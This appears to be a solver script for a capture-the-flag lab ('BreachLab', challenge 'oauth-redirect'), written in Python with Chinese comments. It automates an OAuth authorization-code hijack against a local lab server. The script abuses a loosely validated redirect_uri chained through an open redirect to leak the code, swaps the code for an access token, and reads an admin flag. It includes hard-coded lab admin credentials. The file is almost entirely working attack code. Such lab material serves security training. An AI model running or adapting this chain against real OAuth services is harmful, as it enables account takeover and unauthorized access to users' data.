#!/usr/bin/env python3
"""07 · OAuth 授权码劫持自动化：宽松 redirect_uri → code 泄露 → 换 token → 读 flag。

对应关卡：oauth-redirect
用法：python scripts/python/07_oauth_chain.py [--base-url http://127.0.0.1:8401]
"""
from __future__ import annotations

from urllib.parse import parse_qs, urljoin, urlsplit

from common import build_parser, login, new_session, normalize_base, require_flag


def main() -> None:
    parser = build_parser("BreachLab · OAuth 授权码劫持")
    parser.add_argument("--admin-user", default="admin")
    parser.add_argument("--admin-pass", default="Starport@2024")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    session = new_session(args)
    login(session, base, args.timeout, args.admin_user, args.admin_pass)

    redirect_uri = f"{base}/open?to=/oauth/leak"
    authorize = session.get(
        f"{base}/oauth/authorize",
        params={
            "client_id": "portal",
            "response_type": "code",
            "state": "python-lab",
            "redirect_uri": redirect_uri,
        },
        allow_redirects=False,
        timeout=args.timeout,
    )
    if authorize.status_code not in (301, 302, 303, 307, 308):
        raise SystemExit(f"[-] 授权端点未返回重定向：HTTP {authorize.status_code} {authorize.text[:200]}")
    first_redirect = urlsplit(authorize.headers["Location"], base)
    print(f"[*] 授权跳转 1：{first_redirect.geturl()}")

    leak_redirect = session.get(authorize.headers["Location"], allow_redirects=False, timeout=args.timeout)
    if leak_redirect.status_code not in (301, 302, 303, 307, 308):
        raise SystemExit(f"[-] /open 未返回重定向：HTTP {leak_redirect.status_code}")
    leak_url = urlsplit(leak_redirect.headers["Location"])
    print(f"[*] 跳转 2（攻击者页面地址）：{leak_url.geturl()}")
    codes = parse_qs(leak_url.query).get("code")
    if not codes:
        raise SystemExit(f"[-] 重定向地址中没有 code：{leak_url.geturl()}")
    code = codes[0]

    token_response = session.post(
        f"{base}/oauth/token",
        json={"grant_type": "authorization_code", "client_id": "portal", "code": code},
        timeout=args.timeout,
    )
    if not token_response.ok:
        raise SystemExit(f"[-] 换取 token 失败：HTTP {token_response.status_code} {token_response.text[:200]}")
    access_token = token_response.json().get("access_token")
    if not access_token:
        raise SystemExit(f"[-] token 响应中没有 access_token：{token_response.text[:160]}")
    print("[*] 已用泄露的授权码换取 access_token")

    flag_response = session.get(
        f"{base}/api/admin/oauth-flag",
        headers={"Authorization": f"Bearer {access_token}"},
        timeout=args.timeout,
    )
    require_flag("oauth-redirect", flag_response.text)


if __name__ == "__main__":
    main()
